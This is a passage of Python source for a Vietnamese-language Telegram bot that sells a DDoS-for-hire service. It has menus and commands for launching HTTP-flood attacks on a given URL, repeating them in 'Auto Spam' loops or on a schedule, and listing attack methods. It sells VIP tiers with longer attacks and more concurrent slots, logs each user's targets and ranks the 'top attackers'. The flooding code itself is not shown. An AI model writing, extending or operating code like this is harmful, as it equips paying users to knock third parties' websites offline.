        [InlineKeyboardButton("📋 Task của tôi", callback_data="menu:tasks"),
         InlineKeyboardButton("💎 Nâng cấp VIP", callback_data="menu:vip")],
        [InlineKeyboardButton("👤 Hồ sơ", callback_data="menu:profile"),
         InlineKeyboardButton("🧰 Công cụ", callback_data="menu:tools")],
        [InlineKeyboardButton("🏆 Xếp hạng", callback_data="cmd:top"),
         InlineKeyboardButton("🎫 Hỗ trợ", callback_data="cmd:ticket")],
        [InlineKeyboardButton("📢 Nhóm hỗ trợ", url=GROUP_LINK),
         InlineKeyboardButton("👨‍💻 Admin", url="https://t.me/zentra999")],
    ])

    if edit and update.callback_query:
        await edit_or_reply(update.callback_query.message, text, kb)
        return
    await update.effective_message.reply_text(
        text, parse_mode='HTML', reply_markup=kb, disable_web_page_preview=True
    )


async def show_attack_menu(update, context):
    q = update.callback_query
    await safe_cb_answer(q)

    text = (
        "⚔️ <b>Khu vực tấn công</b>\n\n"
        "💥 <b>Tấn công đơn</b> — một đợt\n"
        "🔄 <b>Auto Spam</b> — lặp theo chu kỳ\n"
        "⏰ <b>Đặt lịch</b> — hẹn giờ (VIP)\n"
        "🛑 <b>Dừng khẩn cấp</b> — Admin, hủy mọi tiến trình\n"
        "⏹ <b>Dừng task của tôi</b> — /stop\n\n"
        "<i>Nhấn nút để xem cú pháp và ví dụ.</i>"
    )

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("💥 Tấn công", callback_data="cmd:attack"),
         InlineKeyboardButton("🔄 Auto Spam", callback_data="cmd:spam")],
        [InlineKeyboardButton("⏰ Đặt lịch", callback_data="cmd:schedule"),
         InlineKeyboardButton("🛑 Dừng khẩn cấp", callback_data="cmd:pkill")],
        [InlineKeyboardButton("⏹ Dừng task của tôi", callback_data="task:stopall")],
        [InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main")],
    ])

    await edit_or_reply(q.message, text, kb)


async def show_tools_menu(update, context):
    q = update.callback_query
    await safe_cb_answer(q)

    text = (
        "🧰 <b>Công cụ</b>\n\n"
        "🧬 <b>Methods</b> — danh sách phương thức\n"
        "🌐 <b>Check host</b> — ping &amp; HTTP status\n"
        "👤 <b>Hồ sơ</b> — slot, cooldown, quyền\n"
        "💎 <b>Bảng giá VIP</b> — so sánh các gói\n"
        "📜 <b>Lịch sử</b> — các lần đã chạy\n"
        "📊 <b>Thống kê</b> — tổng quan cá nhân\n"
        "📡 <b>Trạng thái</b> — slot, queue, uptime\n"
        "🎁 <b>Giới thiệu</b> — nhận thêm VIP/quota\n\n"
        "<i>Chọn công cụ bên dưới 👇</i>"
    )

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🧬 Methods", callback_data="cmd:methods"),
         InlineKeyboardButton("🌐 Check host", callback_data="cmd:check")],
        [InlineKeyboardButton("👤 Hồ sơ", callback_data="menu:profile"),
         InlineKeyboardButton("💎 Bảng giá VIP", callback_data="menu:vip")],
        [InlineKeyboardButton("📜 Lịch sử", callback_data="menu:history"),
         InlineKeyboardButton("📊 Thống kê", callback_data="menu:stats")],
        [InlineKeyboardButton("📡 Trạng thái", callback_data="menu:status"),
         InlineKeyboardButton("🎁 Giới thiệu", callback_data="menu:referral")],
        [InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main")],
    ])

    await edit_or_reply(q.message, text, kb)


def _build_vip_text(user_id):
    rows = db_query(
        'SELECT package_name, max_time, quota, can_spam, can_schedule, cooldown, max_concurrent '
        'FROM vip_packages ORDER BY package_name',
        fetch=True
    ) or []

    lines = ["💎 <b>Bảng giá VIP</b>", ""]
    cfg = get_vip_config(user_id)
    if cfg:
        lines.append(
            f"Gói hiện tại: <b>{escape(str(cfg['package']))}</b>"
            f"{_expiry_line(cfg.get('expires_at'))}"
        )
        lines.append("")

    if not rows:
        lines.append("<i>Chưa có gói VIP nào.</i>")
    for name, max_time, quota, can_spam, can_schedule, cooldown, max_concurrent in rows:
        price = VIP_PRICES.get(str(name).upper(), "Liên hệ")
        feats = [f"{max_time}s", f"{max_concurrent} slot", f"{cooldown}s CD"]
        if quota and int(quota) > 0:
            feats.append(f"{quota} lượt/ngày")
        else:
            feats.append("♾ lượt/ngày")
        if can_schedule:
            feats.append("✅ Lịch")
        if can_spam:
            feats.append("✅ Spam")
        lines.append(f"<b>{escape(str(name))}</b> — <code>{price}</code>")
        lines.append("▸ " + " • ".join(feats))
        lines.append("")

    lines.extend(["📅 Quota reset lúc 00:00 (giờ VN)", "💳 Thanh toán: @zentra999"])
    return "\n".join(lines), rows


async def show_vip_menu(update, context):
    q = update.callback_query
    await safe_cb_answer(q)

    text, rows = _build_vip_text(q.from_user.id)

    kb_rows = []
    buy_buttons = [
        InlineKeyboardButton(f"💬 Mua {name}", url="https://t.me/zentra999")
        for name, *_ in rows
    ]
    for i in range(0, len(buy_buttons), 2):
        kb_rows.append(buy_buttons[i:i + 2])
    kb_rows.append([InlineKeyboardButton("💳 Gia hạn VIP", callback_data="vip:renew")])
    kb_rows.append([InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main")])

    await edit_or_reply(q.message, text, InlineKeyboardMarkup(kb_rows))


def _parse_vip_expiry(expires_at):
    if not expires_at:
        return None
    try:
        return datetime.strptime(expires_at, '%d-%m-%Y %H:%M').replace(
            tzinfo=timezone('Asia/Ho_Chi_Minh')
        )
    except Exception:
        return None


def _vip_remaining_text(expires_at):
    exp = _parse_vip_expiry(expires_at)
    if not exp:
        return ""
    left = exp - datetime.now(timezone('Asia/Ho_Chi_Minh'))
    if left.total_seconds() <= 0:
        return "đã hết hạn"
    days = left.days
    hours = left.seconds // 3600
    if days > 0:
        return f"còn {days} ngày {hours} giờ"
    minutes = (left.seconds % 3600) // 60
    if hours > 0:
        return f"còn {hours} giờ {minutes} phút"
    return f"còn {minutes} phút"


def _vip_reminder_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("💎 Gia hạn ngay", callback_data="vip:renew")],
        [InlineKeyboardButton("👤 Hồ sơ", callback_data="menu:profile")],
    ])


async def show_renew_menu(update, context):
    q = update.callback_query
    await safe_cb_answer(q)
    cfg = get_vip_config(q.from_user.id)

    if not cfg:
        text = (
            "💳 <b>Gia hạn VIP</b>\n\n"
            "<i>Bạn chưa có gói VIP đang hoạt động.</i>\n"
            "Xem bảng giá để chọn gói phù hợp."
        )
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("💎 Xem bảng giá VIP", callback_data="menu:vip")],
            [InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main")],
        ])
        await edit_or_reply(q.message, text, kb)
        return

    pkg = str(cfg['package'])
    price = VIP_PRICES.get(pkg.upper(), "Liên hệ")
    exp = cfg.get('expires_at')
    exp_line = f"⏰ Hết hạn: <b>{escape(str(exp))}</b>" if exp else "⏰ Hết hạn: <b>Không giới hạn</b>"
    remain_line = f"\n⏳ {_vip_remaining_text(exp)}" if exp else ""
    text = (
        "💳 <b>Gia hạn VIP</b>\n\n"
        f"📦 Gói: <b>{escape(pkg)}</b>\n"
        f"{exp_line}{remain_line}\n"
        f"💵 Giá: <code>{price}</code>\n\n"
        "<i>Gửi yêu cầu để Admin xác nhận thanh toán và gia hạn.</i>"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("📩 Gửi yêu cầu gia hạn", callback_data="vip:renew:confirm")],
        [InlineKeyboardButton("💬 Liên hệ Admin", url="https://t.me/zentra999")],
        [InlineKeyboardButton("◀️ Quay lại", callback_data="menu:vip")],
    ])
    await edit_or_reply(q.message, text, kb)


async def confirm_vip_renew(update, context):
    q = update.callback_query
    user_id = q.from_user.id
    cfg = get_vip_config(user_id)

    if not cfg:
        await safe_cb_answer(q, "Bạn chưa có gói VIP đang hoạt động.", show_alert=True)
        await show_renew_menu(update, context)
        return

    existing = db_query(
        "SELECT id FROM tickets WHERE user_id=? AND status='open' "
        "AND content LIKE '[GIA HẠN VIP]%' ORDER BY id DESC LIMIT 1",
        (user_id,), fetch=True
    )
    if existing:
        ticket_id = existing[0][0]
        await safe_cb_answer(q, f"⏳ Yêu cầu #{ticket_id} đang chờ xử lý.", show_alert=True)
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("💬 Liên hệ Admin", url="https://t.me/zentra999")],
            [InlineKeyboardButton("◀️ Quay lại", callback_data="menu:vip")],
        ])
        await edit_or_reply(
            q.message,
            f"⏳ <b>Đã có yêu cầu gia hạn #{ticket_id}</b>\n\n"
            "Admin sẽ xử lý và liên hệ với bạn sớm.",
            kb
        )
        return

    pkg = str(cfg['package'])
    exp = cfg.get('expires_at') or 'Không giới hạn'
    price = VIP_PRICES.get(pkg.upper(), "Liên hệ")
    now = get_thoi_gian_vn()
    content = f"[GIA HẠN VIP] {pkg} | Hết hạn: {exp} | Gia hạn 30 ngày"
    db_query(
        'INSERT INTO tickets (user_id, content, created_at) VALUES (?, ?, ?)',
        (user_id, content, now)
    )
    ticket_id = db_query('SELECT last_insert_rowid()', fetch=True)[0][0]
    username = q.from_user.username or q.from_user.full_name or str(user_id)

    admin_text = (
        f"🎫 <b>YÊU CẦU GIA HẠN VIP #{ticket_id}</b>\n\n"
        f"👤 @{escape(str(username))} (<code>{user_id}</code>)\n"
        f"📦 Gói: <b>{escape(pkg)}</b>\n"
        f"⏰ Hết hạn hiện tại: <b>{escape(str(exp))}</b>\n"
        f"💵 Giá: <code>{price}</code>\n"
        f"🕒 {now}\n\n"
        f"💡 Gia hạn: <code>/vipuser {escape(pkg)} {user_id} 30</code>\n"
        f"📝 Reply: <code>/replyticket {ticket_id} [nội dung]</code>"
    )
    for admin in ORIGINAL_ADMINS:
        try:
            await context.bot.send_message(chat_id=admin, text=admin_text, parse_mode='HTML')
        except Exception:
            pass

    await safe_cb_answer(q, "✅ Đã gửi yêu cầu gia hạn.")
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("💬 Liên hệ Admin", url="https://t.me/zentra999")],
        [InlineKeyboardButton("◀️ Quay lại", callback_data="menu:vip")],
    ])
    await edit_or_reply(
        q.message,
        f"✅ <b>Đã gửi yêu cầu gia hạn #{ticket_id}</b>\n\n"
        f"📦 Gói: <b>{escape(pkg)}</b>\n"
        f"⏰ Hết hạn hiện tại: <b>{escape(str(exp))}</b>\n"
        f"💵 Giá: <code>{price}</code>\n\n"
        "<i>Admin sẽ xác nhận thanh toán và kích hoạt gia hạn.</i>",
        kb
    )


def _vip_reminder_text(package, expires_at, threshold):
    pkg = escape(str(package))
    exp = escape(str(expires_at))
    if threshold == 0:
        return (
            "🔴 <b>VIP đã hết hạn</b>\n\n"
            f"📦 Gói: <b>{pkg}</b>\n"
            f"⏰ Hết hạn: <b>{exp}</b>\n\n"
            "Gia hạn để tiếp tục sử dụng các quyền VIP."
        )
    return (
        "⏰ <b>VIP sắp hết hạn</b>\n\n"
        f"📦 Gói: <b>{pkg}</b>\n"
        f"⏰ Hết hạn: <b>{exp}</b>\n"
        f"⏳ {_vip_remaining_text(expires_at)}\n\n"
        "Gia hạn ngay để không bị gián đoạn."
    )


async def _check_vip_reminders(app):
    rows = db_query(
        'SELECT user_id, package_name, expires_at FROM vip_users WHERE expires_at IS NOT NULL',
        fetch=True
    ) or []
    now = datetime.now(timezone('Asia/Ho_Chi_Minh'))

    for user_id, package_name, exp_str in rows:
        exp = _parse_vip_expiry(exp_str)
        if not exp:
            continue
        left = exp - now
        if left.total_seconds() <= 0:
            threshold = 0
        elif left <= timedelta(days=1):
            threshold = 1
        elif left <= timedelta(days=3):
            threshold = 3
        else:
            continue

        already = db_query(
            'SELECT 1 FROM vip_reminders WHERE user_id=? AND expires_at=? AND threshold=?',
            (user_id, exp_str, threshold), fetch=True
        )
        if already:
            if threshold == 0:
                db_query('DELETE FROM vip_users WHERE user_id=? AND expires_at=?', (user_id, exp_str))
                invalidate_vip_cache(user_id)
            continue

        sent = False
        try:
            await app.bot.send_message(
                chat_id=user_id,
                text=_vip_reminder_text(package_name, exp_str, threshold),
                parse_mode='HTML',
                reply_markup=_vip_reminder_keyboard()
            )
            sent = True
        except Exception as e:
            logger.warning(f"VIP reminder send fail user={user_id}: {e}")

        if sent:
            db_query(
                'INSERT OR REPLACE INTO vip_reminders (user_id, expires_at, threshold, sent_at) '
                'VALUES (?, ?, ?, ?)',
                (user_id, exp_str, threshold, get_thoi_gian_vn())
            )
        if threshold == 0:
            db_query('DELETE FROM vip_users WHERE user_id=? AND expires_at=?', (user_id, exp_str))
            invalidate_vip_cache(user_id)


async def vip_reminder_loop(app):
    await asyncio.sleep(10)
    while True:
        try:
            await _check_vip_reminders(app)
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.error(f"VIP reminder loop error: {e}")
        await asyncio.sleep(300)


async def show_profile_menu(update, context):
    q = update.callback_query
    await safe_cb_answer(q)

    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("📜 Lịch sử", callback_data="menu:history"),
         InlineKeyboardButton("📊 Thống kê", callback_data="menu:stats")],
        [InlineKeyboardButton("🎫 Quota", callback_data="menu:quota"),
         InlineKeyboardButton("💎 Nâng cấp VIP", callback_data="menu:vip")],
        [InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main")],
    ])
    await edit_or_reply(q.message, _build_profile_text(q.from_user.id), kb)


COMMAND_TIPS = {
    "attack": {
        "title": "💥 Tấn công đơn",
        "usage": "/attack [method] [url] [time]",
        "example": "/attack httpflood https://example.com 60",
        "note": "Thêm <code>--dry-run</code> để xem trước mà không chạy.",
        "back": "menu:attack",
    },
    "spam": {
        "title": "🔄 Auto Spam",
        "usage": "/spam [method] [url] [time]",
        "example": "/spam httpflood https://example.com 60",
        "note": "Dừng vòng lặp bằng <code>/stopspam</code>.",
        "back": "menu:attack",
    },
    "schedule": {
        "title": "⏰ Đặt lịch",
        "usage": "/schedule HH:MM method url time\n/schedule spam HH:MM method url time",
        "example": "/schedule 21:30 httpflood https://example.com 60",
        "note": "Dành cho VIP. Hủy lịch: <code>/delschedule [mã]</code>.",
        "back": "menu:attack",
    },
    "pkill": {
        "title": "🛑 Dừng khẩn cấp",
        "usage": "/pkill",
        "example": "",
        "note": "Chỉ Admin. Hủy toàn bộ task và tiến trình đang chạy.",
        "back": "menu:attack",
    },
    "me": {
        "title": "👤 Hồ sơ cá nhân",
        "usage": "/me",
        "example": "",
        "note": "Xem cấp bậc, slot và cooldown của bạn.",
        "back": "menu:tools",
    },
    "methods": {
        "title": "🧬 Danh sách Methods",
        "usage": "/methods",
        "example": "",
        "note": "Xem các phương thức đang có sẵn.",
        "back": "menu:tools",
    },
    "check": {
        "title": "🌐 Kiểm tra Host",
        "usage": "/check [url]",
        "example": "/check https://google.com",
        "note": "Kiểm tra HTTP status và thời gian phản hồi.",
        "back": "menu:tools",
    },
    "price": {
        "title": "💎 Bảng giá VIP",
        "usage": "/price",
        "example": "",
        "note": "So sánh các gói VIP hiện có.",
        "back": "menu:vip",
    },
    "top": {
        "title": "🏆 Bảng xếp hạng",
        "usage": "/top",
        "example": "",
        "note": "Top 10 attacker theo số lần tấn công.",
        "back": "menu:main",
    },
    "ticket": {
        "title": "🎫 Gửi Ticket",
        "usage": "/ticket [nội dung]",
        "example": "/ticket Bot không chạy đúng",
        "note": "Gửi yêu cầu hỗ trợ tới Admin.",
        "back": "menu:main",
    },
}


async def show_command_tip(update, context):
    q = update.callback_query
    cmd = q.data.split(":", 1)[1]
    tip = COMMAND_TIPS.get(cmd)

    if not tip:
        await safe_cb_answer(q, "❓ Không có hướng dẫn.", show_alert=True)
        return

    await safe_cb_answer(q)
    parts = [
        f"<b>{tip['title']}</b>", "",
        "<b>Cú pháp</b>", f"<code>{escape(tip['usage'])}</code>",
    ]
    if tip.get("example"):
        parts.extend(["", "<b>Ví dụ</b>", f"<code>{escape(tip['example'])}</code>"])
    if tip.get("note"):
        parts.extend(["", f"💡 <i>{tip['note']}</i>"])

    kb = InlineKeyboardMarkup([[
        InlineKeyboardButton("◀️ Quay lại", callback_data=tip.get("back", "menu:main"))
    ]])
    await edit_or_reply(q.message, "\n".join(parts), kb)


async def noop_callback(update, context):
    await safe_cb_answer(update.callback_query)


def paginate(items, page, per_page=10):
    start = (page - 1) * per_page
    return items[start:start + per_page], (start + per_page) < len(items)


async def methods_paginated(update, context, page=1):
    q = update.callback_query
    methods_data = get_all_methods()
    is_admin_view = is_admin(q.from_user.id)
    all_methods = [
        (name, data) for name, data in methods_data.items()
        if is_admin_view or data.get('enabled', 1)
    ]

    back_kb = InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Quay lại", callback_data="menu:tools")]])

    if not all_methods:
        await safe_cb_answer(q, "📭 Chưa có method!", show_alert=True)
        await edit_or_reply(q.message, "📭 <b>Chưa có method nào.</b>", back_kb)
        return

    total_pages = max((len(all_methods) + 9) // 10, 1)
    page = max(1, min(page, total_pages))
    page_items, has_next = paginate(all_methods, page, per_page=10)

    text = f"🧬 <b>Methods</b> · {page}/{total_pages}\n"
    if not is_admin_view:
        text += "<i>Chỉ hiển thị method đang bật.</i>\n"
    text += "\n"
    for name, data in page_items:
        icon = "👑" if data.get('visibility') == 'VIP' else "🔰"
        mtype = escape(str(data.get('type', 'UNK')))
        category = escape(str(data.get('category') or 'Chung'))
        default_time = data['time']
        max_time = int(data.get('max_time') or 0)
        time_txt = f"{default_time}s"
        if max_time > 0 and max_time != default_time:
            time_txt += f" (max {max_time}s)"
        elif max_time == 0:
            time_txt += " (max ♾)"
        status = "" if data.get('enabled', 1) else " · 🔴 <i>tắt</i>"
        text += (
            f"{icon} <b>{escape(str(name))}</b> · {mtype} · {category} · "
            f"{time_txt}{status}\n"
        )
        desc = str(data.get('description') or '').strip()
        if desc:
            if len(desc) > 90:
                desc = desc[:87] + '...'
            text += f"   ↳ <i>{escape(desc)}</i>\n"

    kb_rows = []
    nav = []
    if page > 1:
        nav.append(InlineKeyboardButton("◀️", callback_data=f"methods:page:{page-1}"))
    nav.append(InlineKeyboardButton(f"{page}/{total_pages}", callback_data="noop"))
    if has_next:
        nav.append(InlineKeyboardButton("▶️", callback_data=f"methods:page:{page+1}"))
    kb_rows.append(nav)
    kb_rows.append([InlineKeyboardButton("◀️ Quay lại", callback_data="menu:tools")])

    await edit_or_reply(q.message, text, InlineKeyboardMarkup(kb_rows))


async def logs_paginated(update, context, page=1):
    q = update.callback_query
    rows = db_query(
        'SELECT username, target, method, duration, time_at FROM attack_logs ORDER BY id DESC LIMIT 100',
        fetch=True
    )

    back_kb = InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main")]])

    if not rows:
        await safe_cb_answer(q, "📭 Chưa có logs!", show_alert=True)
        await edit_or_reply(q.message, "📭 <b>Chưa có logs nào.</b>", back_kb)
        return

    total_pages = max((len(rows) + 4) // 5, 1)
    page = max(1, min(page, total_pages))
    page_items, has_next = paginate(rows, page, per_page=5)

    text = f"📜 <b>Logs</b> · {page}/{total_pages}\n\n"
    for i, r in enumerate(page_items, start=(page - 1) * 5 + 1):
        text += (
            f"<b>#{i:03d}</b>  👤 {escape(str(r[0] or 'Ẩn danh'))}\n"
            f"🎯 {escape(str(r[1]))}\n"
            f"⚡ {escape(str(r[2]).upper())} • <b>{r[3]}s</b>\n"
            f"🕒 {escape(str(r[4]))}\n"
            f"{'─' * 18}\n"
        )

    kb_rows = []
    nav = []
    if page > 1:
        nav.append(InlineKeyboardButton("◀️", callback_data=f"logs:page:{page-1}"))
    nav.append(InlineKeyboardButton(f"{page}/{total_pages}", callback_data="noop"))
    if has_next:
        nav.append(InlineKeyboardButton("▶️", callback_data=f"logs:page:{page+1}"))
    kb_rows.append(nav)
    kb_rows.append([InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main")])

    await edit_or_reply(q.message, text, InlineKeyboardMarkup(kb_rows))


async def history_paginated(update, context, page=1):
    q = update.callback_query
    user_id = q.from_user.id
    rows = db_query(
        'SELECT target, method, duration, time_at FROM attack_logs '
        'WHERE user_id=? ORDER BY id DESC LIMIT 100',
        (user_id,), fetch=True
    )
    back_kb = InlineKeyboardMarkup([[InlineKeyboardButton("◀️ Quay lại", callback_data="menu:profile")]])

    if not rows:
        await safe_cb_answer(q, "📭 Chưa có lịch sử!", show_alert=True)
        await edit_or_reply(
            q.message,
            "📜 <b>Lịch sử của bạn</b>\n\n<i>Chưa có lần tấn công nào.</i>",
            back_kb
        )
        return

    total_pages = max((len(rows) + 4) // 5, 1)
    page = max(1, min(page, total_pages))
    page_items, has_next = paginate(rows, page, per_page=5)

    text = f"📜 <b>Lịch sử của bạn</b> · {page}/{total_pages}\n\n"
    for i, (target, method, duration, time_at) in enumerate(page_items, start=(page - 1) * 5 + 1):
        text += (
            f"<b>#{i:03d}</b> · {escape(str(time_at))}\n"
            f"🎯 {escape(str(target))}\n"
            f"⚡ {escape(str(method).upper())} · <b>{duration}s</b>\n"
            f"{'─' * 18}\n"
        )

    kb_rows = []
    nav = []
    if page > 1:
        nav.append(InlineKeyboardButton("◀️", callback_data=f"history:page:{page - 1}"))
    nav.append(InlineKeyboardButton(f"{page}/{total_pages}", callback_data="noop"))
    if has_next:
        nav.append(InlineKeyboardButton("▶️", callback_data=f"history:page:{page + 1}"))
    kb_rows.append(nav)
    kb_rows.append([
        InlineKeyboardButton("📊 Thống kê", callback_data="menu:stats"),
        InlineKeyboardButton("◀️ Quay lại", callback_data="menu:profile"),
    ])
    await edit_or_reply(q.message, text, InlineKeyboardMarkup(kb_rows))


async def history_command(update, context):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    page = 1
    if context.args:
        try:
            page = max(1, int(context.args[0]))
        except ValueError:
            pass
    await history_paginated(_fake_callback_update(update), context, page)


async def personal_stats(update, context):
    q = update.callback_query if getattr(update, 'callback_query', None) else None
    user_id = q.from_user.id if q else update.message.from_user.id

    total_rows = db_query(
        'SELECT COUNT(*), COALESCE(SUM(duration), 0), COUNT(DISTINCT target) '
        'FROM attack_logs WHERE user_id=?',
        (user_id,), fetch=True
    )
    total_count, total_duration, unique_targets = total_rows[0] if total_rows else (0, 0, 0)

    today_str = datetime.now(timezone('Asia/Ho_Chi_Minh')).strftime('%d-%m-%Y')
    today_rows = db_query(
        'SELECT COUNT(*) FROM attack_logs WHERE user_id=? AND time_at LIKE ?',
        (user_id, f'%| {today_str}'), fetch=True
    )
    today_count = today_rows[0][0] if today_rows else 0

    method_rows = db_query(
        'SELECT method, COUNT(*) AS c FROM attack_logs WHERE user_id=? '
        'GROUP BY method ORDER BY c DESC LIMIT 1',
        (user_id,), fetch=True
    )
    top_method = f"{method_rows[0][0]} ({method_rows[0][1]})" if method_rows else "—"

    target_rows = db_query(
        'SELECT target, COUNT(*) AS c FROM attack_logs WHERE user_id=? '
        'GROUP BY target ORDER BY c DESC LIMIT 1',
        (user_id,), fetch=True
    )
    top_target = f"{target_rows[0][0]} ({target_rows[0][1]})" if target_rows else "—"

    last_rows = db_query(
        'SELECT time_at FROM attack_logs WHERE user_id=? ORDER BY id DESC LIMIT 1',
        (user_id,), fetch=True
    )
    last_attack = last_rows[0][0] if last_rows else "—"

    rank_icon, rank_text = _get_rank(user_id)
    text = (
        "📊 <b>Thống kê cá nhân</b>\n\n"
        f"{rank_icon} <b>{escape(rank_text)}</b>\n"
        f"🆔 ID: <code>{user_id}</code>\n\n"
        f"⚔️ Tổng attack: <b>{total_count:,}</b>\n"
        f"📅 Hôm nay: <b>{today_count:,}</b>\n"
        f"🎯 Target khác nhau: <b>{unique_targets:,}</b>\n"
        f"⏱ Tổng thời gian: <b>{total_duration:,}s</b>\n"
        f"{_quota_line(user_id)}\n\n"
        f"🔥 Method hay dùng: <b>{escape(top_method)}</b>\n"
        f"🌐 Target hay dùng: <b>{escape(top_target)}</b>\n"
        f"🕒 Lần gần nhất: <b>{escape(str(last_attack))}</b>"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 Làm mới", callback_data="menu:stats"),
         InlineKeyboardButton("📜 Lịch sử", callback_data="menu:history")],
        [InlineKeyboardButton("◀️ Quay lại", callback_data="menu:profile")],
    ])

    if q:
        await edit_or_reply(q.message, text, kb)
    else:
        await update.message.reply_text(text, parse_mode='HTML', reply_markup=kb)


async def personal_stats_command(update, context):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    await personal_stats(update, context)


async def quota_screen(update, context):
    q = update.callback_query if getattr(update, 'callback_query', None) else None
    user_id = q.from_user.id if q else update.message.from_user.id
    st = get_quota_status(user_id)
    cfg = get_vip_config(user_id)
    plan = f"VIP · {escape(str(cfg['package']))}" if cfg else "MEMBER"

    if st['unlimited']:
        usage = (
            f"📊 Đã dùng hôm nay: <b>{st['used']}</b>\n"
            "♾ <b>Không giới hạn</b>"
        )
    else:
        usage = (
            f"📊 Đã dùng: <b>{st['used']}/{st['limit']}</b>\n"
            f"✅ Còn lại: <b>{st['remaining']}</b>"
        )

    text = (
        "🎫 <b>Quota hôm nay</b>\n\n"
        f"👤 Hạng: <b>{plan}</b>\n"
        f"{usage}\n\n"
        "<i>Quota reset lúc 00:00 (giờ Việt Nam).</i>"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 Làm mới", callback_data="menu:quota"),
         InlineKeyboardButton("👤 Hồ sơ", callback_data="menu:profile")],
    ])
    if q:
        await edit_or_reply(q.message, text, kb)
    else:
        await update.message.reply_text(text, parse_mode='HTML', reply_markup=kb)


async def quota_command(update, context):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    await quota_screen(update, context)


async def status_screen(update, context):
    q = update.callback_query if getattr(update, 'callback_query', None) else None
    active = get_bot_state()
    uptime = str(timedelta(seconds=int(time.time() - START_TIME)))
    workers_online = sum(1 for w in worker_registry.values() if _worker_online(w))
    text = (
        f"{'🟢' if active else '🔴'} <b>Trạng thái hệ thống</b>\n\n"
        f"⚡ Hệ thống: <b>{'Online' if active else 'Bảo trì'}</b>\n"
        f"📶 Slot: <b>{get_global_running_count()}/{get_global_max_concurrent()}</b>\n"
        f"⏳ Hàng đợi: <b>{len(attack_queue)}</b>\n"
        f"⏰ Lịch hẹn: <b>{len(scheduled_tasks)}</b>\n"
        f"🔄 Auto Spam: <b>{len(looping_tasks)}</b>\n"
        f"🖥 Worker: <b>{workers_online}/{len(worker_registry)}</b>\n"
        f"⏱ Uptime: <b>{uptime}</b>\n"
        f"🕒 {get_thoi_gian_vn()}"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 Làm mới", callback_data="menu:status"),
         InlineKeyboardButton("◀️ Quay lại", callback_data="menu:main")],
    ])
    if q:
        await edit_or_reply(q.message, text, kb)
    else:
        await update.message.reply_text(text, parse_mode='HTML', reply_markup=kb)


async def status_command(update, context):
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    await status_screen(update, context)


def _referral_link(user_id):
    return f"https://t.me/{BOT_USERNAME.lstrip('@')}?start=ref_{user_id}"


def _referral_settings():
    try:
        vip_days = max(0, int(get_system_setting("referral_vip_days", "1")))
    except (TypeError, ValueError):
        vip_days = 1
    try:
        quota_bonus = max(0, int(get_system_setting("referral_quota_bonus", "5")))
    except (TypeError, ValueError):
        quota_bonus = 5
    return vip_days, quota_bonus


async def referral_screen(update, context):
    q = update.callback_query if getattr(update, 'callback_query', None) else None
    user_id = q.from_user.id if q else update.message.from_user.id
    db_query('INSERT OR IGNORE INTO joined_users (user_id) VALUES (?)', (user_id,))
    vip_days, quota_bonus = _referral_settings()
    rows = db_query(
        "SELECT COUNT(*), COALESCE(SUM(CASE WHEN reward_type='vip_days' THEN reward_amount ELSE 0 END), 0) "
        "FROM referrals WHERE referrer_id=?",
        (user_id,), fetch=True
    )
    count, vip_total = rows[0] if rows else (0, 0)
    bonus_quota = get_user_bonus_quota(user_id)
    link = _referral_link(user_id)
    text = (
        "🎁 <b>Giới thiệu bạn bè</b>\n\n"
        f"🔗 Link của bạn:\n<code>{escape(link)}</code>\n\n"
        "📌 <b>Phần thưởng mỗi bạn mới:</b>\n"
        f"▸ VIP còn hạn: <b>+{vip_days} ngày VIP</b>\n"
        f"▸ Member: <b>+{quota_bonus} quota</b>\n\n"
        f"👥 Đã giới thiệu: <b>{count}</b>\n"
        f"💎 Tổng ngày VIP nhận: <b>{vip_total}</b>\n"
        f"🎫 Bonus quota: <b>+{bonus_quota}</b>\n\n"
        "<i>Gửi link cho bạn bè, họ bấm /start để được tính.</i>"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔄 Làm mới", callback_data="menu:referral"),
         InlineKeyboardButton("◀️ Quay lại", callback_data="menu:tools")],
    ])
    if q:
        await edit_or_reply(q.message, text, kb)
    else:
        await update.message.reply_text(text, parse_mode='HTML', reply_markup=kb)


async def referral_command(update, context):
    if await check_private_block(update): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    await referral_screen(update, context)


async def process_referral(update, context, referrer_id):
    new_id = update.effective_user.id
    if not referrer_id or referrer_id == new_id:
        return None
    if not (
        is_admin(referrer_id)
        or db_query('SELECT 1 FROM joined_users WHERE user_id=?', (referrer_id,), fetch=True)
        or db_query('SELECT 1 FROM attack_logs WHERE user_id=? LIMIT 1', (referrer_id,), fetch=True)
        or db_query('SELECT 1 FROM vip_users WHERE user_id=?', (referrer_id,), fetch=True)
    ):
        return None
    if get_active_ban(referrer_id):
        return None
    if db_query('SELECT 1 FROM referrals WHERE referred_id=?', (new_id,), fetch=True):
        return None

    vip_days, quota_bonus = _referral_settings()
    cfg = get_vip_config(referrer_id)
    reward_type = 'quota'
    amount = quota_bonus

    if cfg and cfg.get('expires_at') and vip_days > 0:
